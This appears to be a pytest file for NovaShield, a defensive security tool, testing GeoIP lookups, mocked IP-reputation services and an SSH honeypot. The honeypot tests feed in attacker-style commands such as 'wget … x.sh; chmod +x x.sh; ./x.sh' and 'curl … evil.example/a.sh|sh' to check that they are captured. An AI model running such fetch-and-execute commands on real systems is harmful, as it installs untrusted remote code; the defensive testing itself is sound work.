# NovaShield - Copyright (C) 2026 GamerNova.net and Crypto90
# SPDX-License-Identifier: AGPL-3.0-or-later
"""GeoIP/ASN lookups, reputation services, network blocks and the SSH honeypot."""
import asyncio
import gzip
import json

import asyncssh
import httpx
import pytest

from novashield import geo, intel, ssh_honeypot
from novashield.db import session_scope
from novashield.models import HoneypotSession, Setting, ThreatEvent, ThreatIP, utcnow

TSV = """1.0.0.0\t1.0.0.255\t13335\tUS\tCLOUDFLARENET
45.155.204.0\t45.155.205.255\t48721\tNL\tBADHOST-AS bullet proof hosting
5.0.0.0\t5.0.0.127\t0\tNone\tNot routed
185.220.100.0\t185.220.101.255\t60729\tDE\tTOR-EXIT relayon
2a0e:1c80::\t2a0e:1c87:ffff:ffff:ffff:ffff:ffff:ffff\t48721\tNL\tBADHOST-AS bullet proof hosting
2001:db8::\t2001:db8:ffff:ffff:ffff:ffff:ffff:ffff\t64500\tDE\tEXAMPLE-NET
"""


@pytest.fixture()
def geodb(monkeypatch):
    db = geo.GeoDB.parse(TSV.splitlines())
    monkeypatch.setattr(geo, "_db", db)
    return db


def test_geo_lookup_and_prefixes(geodb):
    assert geodb.lookup("45.155.205.233") == {"asn": 48721, "country": "NL", "as_name": "BADHOST-AS bullet proof hosting"}
    assert geodb.lookup("1.0.0.1")["asn"] == 13335
    assert geodb.lookup("5.0.0.1") is None  # "not routed" rows are skipped
    assert geodb.lookup("8.8.8.8") is None
    assert geodb.lookup("2a0e:1c82::1")["asn"] == 48721
    assert geodb.lookup("::ffff:185.220.101.5")["country"] == "DE"
    assert geodb.lookup("not-an-ip") is None
    assert geodb.prefixes(asn=48721) == ["45.155.204.0/23", "2a0e:1c80::/29"]
    assert set(geodb.prefixes(country="de")) == {"185.220.100.0/23", "2001:db8::/32"}
    assert geodb.as_name(60729) == "TOR-EXIT relayon"


def test_geo_load_from_gzip(tmp_path, monkeypatch):
    p = tmp_path / "ip2asn-combined.tsv.gz"
    with gzip.open(p, "wt") as fh:
        fh.write(TSV)
    db = geo._load_file(p)
    assert len(db) == 5 and db.lookup("185.220.100.1")["asn"] == 60729


def test_geo_enrich_threats(geodb):
    with session_scope() as db:
        db.add(ThreatIP(ip="45.155.204.10", score=5, kinds={"ssh_failed": 5}, host_ids=[]))
    with session_scope() as db:
        assert geo.enrich(db) >= 1
    with session_scope() as db:
        t = db.query(ThreatIP).filter(ThreatIP.ip == "45.155.204.10").one()
        assert (t.asn, t.country, t.as_name) == (48721, "NL", "BADHOST-AS bullet proof hosting")


def _mock_transport(log):
    def handler(req: httpx.Request) -> httpx.Response:
        log.append(req)
        if req.url.host == "api.abuseipdb.com" and req.url.path.endswith("/check"):
            assert req.headers["Key"] == "abuse-key"
            ip = req.url.params["ipAddress"]
            score = 100 if ip.startswith("45.155.") else 0
            return httpx.Response(200, json={"data": {"abuseConfidenceScore": score, "totalReports": 812 if score else 0,
                                                      "numDistinctUsers": 120, "isp": "Bad Host", "usageType": "Data Center",
                                                      "isTor": False, "countryCode": "NL"}})
        if req.url.host == "api.abuseipdb.com" and req.url.path.endswith("/report"):
            return httpx.Response(200, json={"data": {"abuseConfidenceScore": 100}})
        if req.url.host == "cti.api.crowdsec.net":
            assert req.headers["x-api-key"] == "cs-key"
            if req.url.path.endswith("/1.1.1.1"):
                return httpx.Response(404, json={"message": "not found"})
            return httpx.Response(200, json={"reputation": "malicious", "behaviors": [{"label": "SSH Bruteforce"}],
                                             "classifications": {"classifications": [{"label": "Bad host"}]},
                                             "scores": {"overall": {"total": 4}}, "background_noise_score": 9, "as_name": "Bad Host"})
        return httpx.Response(404)
    return httpx.MockTransport(handler)


def test_reputation_lookup_boost_and_report(monkeypatch):
    calls: list[httpx.Request] = []
    monkeypatch.setattr(intel, "TRANSPORT", _mock_transport(calls))
    with session_scope() as db:
        cfg = intel.set_config(db, {"abuseipdb_enabled": True, "abuseipdb_key": "abuse-key", "crowdsec_enabled": True,
                                    "crowdsec_key": "cs-key", "abuseipdb_report": True, "boost": 0.5})
        assert cfg["abuseipdb_key_set"] and "abuseipdb_key_enc" not in cfg
        stored = db.get(Setting, "intel").value
        assert "abuse-key" not in json.dumps(stored)  # encrypted at rest
        with pytest.raises(KeyError):
            intel.set_config(db, {"bogus": 1})
    with session_scope() as db:
        cfg = intel.get_config(db)
    rep = asyncio.run(intel.lookup("45.155.205.233", cfg))
    assert rep["verdict"] == "malicious" and rep["abuseipdb"]["score"] == 100 and rep["crowdsec"]["behaviors"] == ["SSH Bruteforce"]
    clean = asyncio.run(intel.lookup("1.1.1.1", cfg))
    assert clean["verdict"] == "clean" and clean["crowdsec"]["reputation"] == "unknown"
    settings = {"shield_threshold": 20, "shield_score_decay_hours": 24, "shield_mode": "protect"}
    with session_scope() as db:
        t = ThreatIP(ip="45.155.205.233", score=6, kinds={"ssh_failed": 6}, host_ids=[], status="observed", last_seen=utcnow())
        db.add(t)
        db.flush()
        assert intel.apply(db, t, rep, settings, cfg) is True
        assert t.score >= 16 and t.rep_verdict == "malicious" and "bad_reputation" in t.kinds
        assert intel.apply(db, t, rep, settings, cfg) is False  # boost only once
    # reporting: categories derived from attack kinds, no NovaShield host data in the comment
    assert intel.report_categories(["ssh_failed", "web_injection"]) == [18, 22, 21, 16]
    with session_scope() as db:  # reports go out for blocked addresses only (a lifted block is not reported)
        db.query(ThreatIP).filter(ThreatIP.ip == "45.155.205.233").one().status = "blocked"
    intel.queue_report("45.155.205.233", {"ssh_failed": 30}, "SSH password guessing x30 - automatically blocked")
    intel.queue_report("10.0.0.5", {"ssh_failed": 30}, "private - never reported")
    sent = asyncio.run(intel.flush_reports())
    assert sent == 1
    rep_req = [r for r in calls if r.url.path.endswith("/report")]
    assert len(rep_req) == 1 and b"45.155.205.233" in rep_req[0].content and b"categories=18%2C22" in rep_req[0].content
    with session_scope() as db:
        assert db.query(ThreatIP).filter(ThreatIP.ip == "45.155.205.233").one().reported_at is not None
    # re-reporting the same IP within 20 minutes is suppressed
    intel.queue_report("45.155.205.233", {"ssh_failed": 30}, "again")
    assert asyncio.run(intel.flush_reports()) == 0


def test_honeypot_fake_shell_answers():
    assert ssh_honeypot.answer("uname -a").startswith("Linux ")
    assert ssh_honeypot.answer("whoami; id") == "root\nuid=0(root) gid=0(root) groups=0(root)"
    out = ssh_honeypot.answer("cd /tmp && wget http://198.51.100.7/x.sh; chmod +x x.sh; ./x.sh")
    assert "Connection timed out" in out and "198.51.100.7" in out
    assert ssh_honeypot.answer("nmap -sS 10.0.0.0/8") == "Command 'nmap' not found, but can be installed with:\napt install nmap"
    assert ssh_honeypot.answer("exit") is None
    assert ssh_honeypot.URL_RE.findall("curl -s https://evil.example/a.sh|sh") == ["https://evil.example/a.sh"]


def test_ssh_honeypot_records_credentials_and_commands(monkeypatch):
    sent = []
    monkeypatch.setattr("novashield.honeypot.notify", lambda *a, **k: sent.append(a))
    monkeypatch.setattr("novashield.notify.notify", lambda *a, **k: sent.append(a))
    monkeypatch.setattr("novashield.realtime.broadcast_block", lambda ips: None)

    async def run():
        st = await ssh_honeypot.reconfigure(0)
        st = await ssh_honeypot.reconfigure(28022, shell=True)
        assert st["listening"], st
        try:
            # wrong password: rejected, but recorded
            with pytest.raises(asyncssh.PermissionDenied):
                async with asyncssh.connect("127.0.0.1", 28022, username="admin", password="S3cret-not-weak", known_hosts=None,
                                            client_keys=None, preferred_auth="password"):
                    pass
            # weak password: lands in the fake shell
            async with asyncssh.connect("127.0.0.1", 28022, username="root", password="123456", known_hosts=None,
                                        client_keys=None, preferred_auth="password") as conn:
                me = ssh_honeypot.identity()
                assert conn.get_extra_info("server_version") == "SSH-2.0-" + me.ssh_version
                r = await conn.run("uname -a; wget http://198.51.100.7/bot.arm7", check=False)
                assert f"Linux {me.hostname} {me.kernel_release}" in r.stdout and "Connection timed out" in r.stdout
            await asyncio.sleep(0.3)
        finally:
            await ssh_honeypot.reconfigure(0)

    asyncio.run(run())
    with session_scope() as db:
        rows = db.query(HoneypotSession).filter(HoneypotSession.port == 28022).order_by(HoneypotSession.id).all()
        assert [r.attempts[0] for r in rows] == [["admin", "S3cret-not-weak"], ["root", "123456"]]
        assert rows[1].logged_in and rows[1].commands == ["uname -a; wget http://198.51.100.7/bot.arm7"]
        assert rows[1].urls == ["http://198.51.100.7/bot.arm7"]
        ev = db.query(ThreatEvent).filter(ThreatEvent.kind == "ssh_honeypot").all()
        assert ev and "admin" in ev[0].sample
        t = db.query(ThreatIP).filter(ThreatIP.ip == "127.0.0.1").one()
        assert t.kinds.get("ssh_honeypot", 0) >= 1
